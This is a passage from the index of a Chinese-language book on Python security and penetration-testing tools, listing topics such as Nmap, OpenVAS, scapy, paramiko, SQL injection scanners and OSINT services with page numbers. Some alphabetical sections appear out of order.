执行以发现漏洞 308-311
用于发现服务 305
用于发现漏洞 305

**Nmap-vulners 脚本**
用于检测漏洞 312, 313

**Nmap-vulscan 脚本**
用于检测漏洞 313-315

**nslookup 工具 226**

**NS 记录 227**

## O

**OAuth 2.0**
URL 142

**OAuth 客户端，Python**
使用 requests-oauthlib 模块实现 142

**OAuth 角色 143**
授权服务器 143
客户端 143
资源所有者 143
资源服务器 143

**OAuth 工作流程 143, 144**
授权码 143
客户端凭证 143
隐式授权 143
资源所有者密码凭证 143

**在线服务**
通过端口扫描 315

**开放重定向漏洞 398**
检测 398-401

**开源情报 (OSINT) 206**
应用 206
BinaryEdge 搜索引擎 217, 218
Blackbird 215, 216
Censys 211
crt.sh 212
DnsDumpster 213
Google Dorks 207
Google Hacking Database 208
Maltego 208, 209
OSINT 框架 214
阶段 207
Photon 210
Shodan 搜索引擎 216
The Harvester 211
WaybackMachine 213

**OpenVAS 漏洞扫描器**
客户端服务 326
安装 325, 326
管理器服务 326
分析报告 333-336
扫描服务 325
创建目标 330, 331
创建任务 331-333
用于扫描目标 329, 330
漏洞数据库 336-338
Web 界面 327, 328
Web 界面，菜单选项 328

**开放漏洞评估系统 (OpenVAS) 324**
使用 Python 访问 338-342
参考链接 324

**操作系统 (OS)**
在 Python 中与其交互 46-49
方法 47

**OptionParser**
使用其管理参数 35

**pcap 文件**
读取 DHCP 请求 183-185
使用 scapy 读取 181-183
写入 186

**OSINT 框架** 214

**OWASP Top 10 项目**
参考链接 365

**PCAP (数据包捕获)** 181

**OWASP ZAP**
主动扫描器 344
使用 Python 与其交互 348-353
模块 323
被动扫描器 344
使用 344-347
用作自动化安全测试工具 342, 344

**pcapy-ng** 154
从数据包中读取头部 155, 157
使用其捕获数据包 154, 155
使用其注入数据包 154
使用其读取 pcap 文件 157, 158

**PDF 文档**
从中提取元数据 443

**Photon**
URL 210

## P

**Pompem**
参考链接 420
用于搜索漏洞 419-423

**包** 31

**数据包**
使用 pcapy-ng 捕获 154
运行头部 155, 157
使用 pcapy-ng 注入 154
使用 scapy 注入 158

**Popen 构造函数**
参考链接 59

**端口扫描器**
高级端口扫描器 90-93
实现 88, 90

**数据包嗅探**
使用 scapy 187-196

**端口扫描**
通过在线服务 315
使用 Nmap 284
使用 python-nmap 287-290

**PacketStorm 类** 421

**paramiko** 259
优点 260
参考链接 481
用于连接 SSH 服务器 258
用于建立 SSH 连接 260-263
用于实现 SSH 服务器 271-275
用于运行命令 266-268
用于暴力破解 SSH 用户凭证 268, 269

**私钥** 258

**代理**
使用 requests 管理 136

**psudohash** 474-476
参考链接 474

**公钥** 258

**pyarmor** 527
用于代码混淆 527-530
参考链接 527

**基于密码的密钥派生函数 2 (PBKDF2)** 516
使用其加密 516, 517

pybinaryedge 模块
URL 217

使用其进行 Firefox 取证 452-456
实现 HTTP 服务器 102, 103
模块和包 28, 29
多进程 66, 67
多线程 67, 68
网络套接字 78, 79
与操作系统 (OS) 交互 46-49
管理参数 31-34
用于访问 OpenVAS 338-342
用于构建匿名 FTP 扫描器 255-258
用于与 OWASP ZAP 交互 348-353
用于管理线程 61
用于读取 ZIP 文件 52, 53
处理 zip 文件 487-490

PyCharm 40
使用其调试 41, 42
URL 39

pycryptodome 499, 500
特性 499
URL 499
用于生成 RSA 签名 508-512

pydicator
使用其生成暴力破解字典 468-474
参考链接 468

PyJWT
使用其工作 149-151

PyMuPDF
用于提取元数据 447, 448

PyPDF2
用于提取元数据 443-447

PyPI
URL 36

PyPI 仓库
参考链接 270

pysftp
用于连接 SSH 服务器 258
用于建立 SSH 连接 270, 271

Python 405
认证机制 137
使用其进行 Chrome 取证 456-459
使用 ThreadPoolExecutor 实现并发 69, 70
异常管理 23-28
读写文件 20-23
处理文件 20
处理文件系统 49

Python 类 14, 15

Python 字典 9-12
从中删除项 12

Python ftplib 模块
使用 248

Python 函数 14
内置函数 13
lambda 函数 13
用户定义函数 13

python-geoip-geolite2 430

python-geoip-python3
安装链接 430

python-gvm 模块 323

Python IDLE
使用其调试 39
URL 39

Python Imaging Library (PIL)
模块 438, 439

Python 继承 16-19
优点 19

**Python 列表 4, 6**
- 向其中添加元素 7
- 在其中搜索元素 8
- 反转 7

**requests 模块**
- 使用其进行 HTTP 摘要认证 139-142

**Python 模块**
- 安装 36
- 用于提取地理位置信息 430-437
- 与 Python 包的区别 31

**requests_oauthlib 模块**
- 使用其实现客户端 144-148
- 使用其实现 OAuth 客户端 142

**python-nmap 287**
- 端口扫描 287-290
- 用于同步和异步扫描 294

**requirements.txt 文件**
- 生成 37

**Python 包**
- 与 Python 模块的区别 31

**响应头**
- 获取 119, 120

**Python 项目**
- 管理依赖项 36

**REST API**
- 使用其发出请求 132-136

**Python 脚本**
- 设置开发环境 39

**反向 shell**
- 使用套接字实现 93, 95

**Python 元组 8**

**RSA (Rivest-Shamir-Adleman) 498, 508**

**python-Wappalyzer 449**

**RSA 签名**
- 使用 pycryptodome 生成 508-512

## R

## S

**原始套接字 79**

**scanless 端口扫描器 315-319**

**Rebex SSH Check 280**
- URL 280

**scapy 158**
- 命令 159-165
- 检测虚假 ARP 攻击 199-201
- 函数 161
- 安装 158, 159
- 网络发现 173-175
- 网络取证 196, 197
- 数据包嗅探 187-196
- 发送数据包 167-170
- 使用其读取 pcap 文件 181-183
- 端口扫描 175-177
- 参考链接 79
- 实现路由追踪 177-180
- 用于检测 ARP 欺骗攻击 198, 199

**远程攻击 406**

**请求头**
- 获取 119, 120

**requests**
- 使用其管理异常 137
- 使用其构建 HTTP 客户端 125-128
- 使用 REST API 发出请求 132-136
- 使用其管理代理 136, 137
- 用于从 URL 获取图像和链接 128-132

secrets 模块 519

密钥，安全生成 520, 521

安全套接字

实现，使用 TLS 和 SSL 模块 107-112

服务器 450

服务

发现，使用 Nmap 脚本 305

Shellator 113

Shodan 搜索引擎 216

简单邮件传输协议 (SMTP) 284

SOA 记录 227

socket 模块 79, 81

客户端套接字方法 81, 83

客户端，使用 87, 88

服务器套接字方法 81, 83

套接字

异常，管理 86, 87

文件，通过套接字发送 104-106

信息，通过套接字收集 83-86

反向 shell，实现 93, 94

用于，实现服务器和客户端 95, 96

用于，端口扫描 88

SpiderFoot

信息，获取 222-225

模块 225, 226

sqlifinder 395

参考链接 395

SQL 注入 385, 386

发现，使用 FuzzDB 项目 241-244

识别易受攻击的网站 386, 388

SQL 注入漏洞

发现，使用 Python 工具 384

扫描，使用 Nmap 端口扫描器 396-398

扫描，使用 sqlifinder 395, 396

sqlmap 388

URL 388

用于，测试网站是否存在 SQL 注入漏洞 390-395

使用 390

ssh-audit

参考链接 275

SSH 连接

建立，使用 paramiko 模块 260-263

建立，使用 pysftp 270, 271

SSH 服务器

连接，使用 paramiko 258

连接，使用 pysftp 258

执行，在 Debian Linux 上 258, 259

实现，使用 paramiko 271-275

安全性，检查 275

执行 ssh-audit 276-279

安装 ssh-audit 276-279

SSH 用户凭证

暴力破解，使用 paramiko 模块 268, 269

SSL 模块

安全套接字，实现 107-111

子域名，通过暴力破解

获取 476-478

subprocess 模块

用于，执行命令 53-59

用于，设置 virtualenv 60, 61

对称密码 500

对称加密 498

对称加密

使用 ciphers 包 517-519

使用 fernet 包 513-516

同步扫描

实现 294-299

使用 python-nmap 294

## T

TCP 客户端

实现 95-99

TCP 服务器

实现 95, 97

The Harvester

URL 211

线程类构造函数

参数 63

线程 61

threading 模块 63

参考链接 63

使用 63-66

ThreadPoolExecutor

执行，使用上下文管理器 71-73

用于，Python 中的并发 69, 70

线程

创建 62

管理，在 Python 中 61

TLS 模块

安全套接字，实现 107-111

Tomcat 服务器

安装 378, 379

测试，使用

ApacheTomcatScanner 379, 380

漏洞，在 Censys 搜索引擎中查找 380-382

漏洞，使用 Nmap 端口扫描器扫描 382-384

传输控制协议 (TCP) 248

TXT 记录 227

## U

UDP 客户端

实现 99-102

UDP 服务器

实现 99, 100

urllib 模块 117-119

参考链接 117

urllib.request

异常，处理 124

文件，下载 122-124

用于，从 URL 提取电子邮件 121

## V

视图对象 11

虚拟环境 (virtualenv) 420

配置 38, 39

管理 36

设置，使用 subprocess 模块 60, 61

使用 37

漏洞 364

检测，使用 Nmap-vulners 脚本 312, 313

检测，使用 Nmap-vulscan 脚本 313-315

发现，使用 Nmap 脚本 305

格式 408-411

搜索 413-416

搜索，在 Vulners 数据库中 416-419

搜索，使用 Vulners Pompem 419-423

严重性 412

漏洞，在 CMS Web 应用程序中

分析 374

使用 CMSmap 375, 376

Vulnx，作为 CMS 扫描器 377, 378

漏洞，在 Tomcat 服务器应用程序中

发现 378

扫描，使用 Nmap 端口扫描器 382-384

Web 模糊测试 237

网站

技术，识别 448

漏洞，在 Web 应用程序中 364

命令注入 365

跨站请求伪造 (XSRF/CSRF) 366

跨站脚本 (XSS) 365

检测过程，自动化 398

检测，使用 Fuxploider 402

开放重定向漏洞，

检测 398-401

敏感数据泄露 366

未验证的重定向和转发 366

Wfuzz 245

URL 244

Wig 450

with 语句

参考链接 23

WordPress 站点

执行 482-487

WriteHat

使用，作为渗透测试报告工具 353-360

漏洞评估工具

特征 324

## X

X-Powered-By 头 450

漏洞，指标

基础组 412

环境组 412

时间组 412

## Z

Zed 攻击代理 (ZAP) 342

Vulners

参考链接 416

Zenmap

参考链接 287

Vulnx 377

参考链接 377

使用，作为 CMS 扫描器 377

ZIP 文件

暴力破解攻击，执行 487

处理，在 Python 中 487-491

读取，使用 Python 52, 53

## W

zip 模块

参考链接 53

Wappalyzer 449

URL 448

WaybackMachine 213

URL 213

WebApp 信息收集器

(WIG) 450, 451

Web 应用程序防火墙 (WAF) 376

Web 浏览器

元数据，提取 452